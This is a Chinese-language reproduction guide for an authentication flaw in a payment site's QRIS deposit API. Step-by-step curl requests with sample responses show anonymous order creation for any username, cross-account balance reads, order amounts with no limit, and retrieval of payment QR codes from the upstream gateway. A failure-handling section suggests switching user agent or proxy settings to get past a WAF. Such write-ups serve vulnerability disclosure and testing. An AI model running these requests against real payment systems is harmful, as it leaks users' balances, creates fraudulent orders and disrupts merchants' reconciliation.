## 一、前置条件
- 出网可达 https://TARGET（Express 风格 /api/*），直连：curl 加 --noproxy '*'，固定浏览器 UA。
- 无需账号、无需 token、无需 Cookie。
- 一个已知或猜测的会员 username（会员站用户名即账号，常见形如 zx22bcaa0ce、xpz7098961；username 不存在也会建档成单）。
- 出码依赖上游共享收单网关（ 类），checkout 页公开无鉴权。

## 二、请求 / 命令
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'

# STEP1 负控：无 token 与伪造 token 应得到同样结果
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/api/payment/qris/create' \
 -H 'Content-Type: application/json' -d '{"amount":10000,"username":"VICTIM"}'
# → 200 {"success":true,"transaction":{"id":"DEP-137960","paymentId":"pay_cd4cfa7f98ce0507","userId":"GUEST","username":"VICTIM","amount":10347,"creditAmount":10000}}
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/api/payment/qris/create' \
 -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0.x' -H 'Content-Type: application/json' \
 -d '{"amount":10000,"username":"VICTIM"}' # 同样 200 = 完全不鉴权

# STEP2 匿名读余额（id 或 paymentId 均可）
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/api/payment/qris/status/DEP-137960'
# → 200 {"success":true,"status":"pending","paid":false,"amount":10347,"newBalance":44777}

# STEP3 限额探测（无上限）
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/api/payment/qris/create' \
 -H 'Content-Type: application/json' -d '{"amount":999999999,"username":"VICTIM"}'
# → 200 {"id":"DEP-193208","amount":1007000223,"creditAmount":999999999}（amount 含 unique_code 凑整）

# STEP4 匿名从上游收银台取完整支付码
curl -sS --noproxy '*' -A "$UA" 'https://PAYGW/gateaway/checkout/pay_<hex>'
# → 200 {"data":{"amount":10347,"ref":"DEP-137960","note":"Deposit VICTIM","qr_string":"0002010102122661..."}}
curl -sS --noproxy '*' -A "$UA" 'https://PAYGW/gateaway/checkout/pay_<hex>/qr.png' -o qr.png

# STEP5 证明建单进站点交易流水（需一个有效会员 token 查看本站流水；或运营后台证据）
GET /api/user/transactions → 可见上述 DEP-id 状态 pending

## 三、判据
- create 返回 200 且含 target128.example.com(DEP-xxxxxx)/paymentId、userId=GUEST → 匿名建单成立（归属与 username 解耦）。
- status 匿名 200 且出现 newBalance 数值 → 跨账号余额泄露成立（newBalance 仅在该用户名余额>0 时回显）。
- amount 极大仍 200 → 无金额上限。
- checkout 匿名 200 且回显 qr_string、ref 与建单 id 一致 → 支付要素公开可取。
- 订单出现在站点交易流水（/api/user/transactions）→ 确认是真实落库的业务单，非纯回执。

## 四、边界 / 失败常见原因
- 不能凭空置 paid：status.paid 只由上游真实回调置真，本链路只能产生 pending 单。真实到账需有人实际扫码付款，勿把 200 当成"已入账"。
- 建单无副作用防护：每发一次就落一笔 pending 挂单（含 expiresAt 到期），批量测试会污染对账、产生孤儿单，需运营按 txId 手工清理——验证时务必控制次数，不要刷量。
- DEP id 为随机不连续，不能顺序枚举；需先 create 拿到。
- 余额查询依赖 username 准确；错误 username 建档后 newBalance 可能为 0/缺失。
- 若 create 返回 401/需登录：该实例已加鉴权或 WAF（换 --noproxy、换 UA，确认前置）。
- 伪造 token 与无 token 结果一致即可判定"完全不校验"；两者不同则只是弱校验。
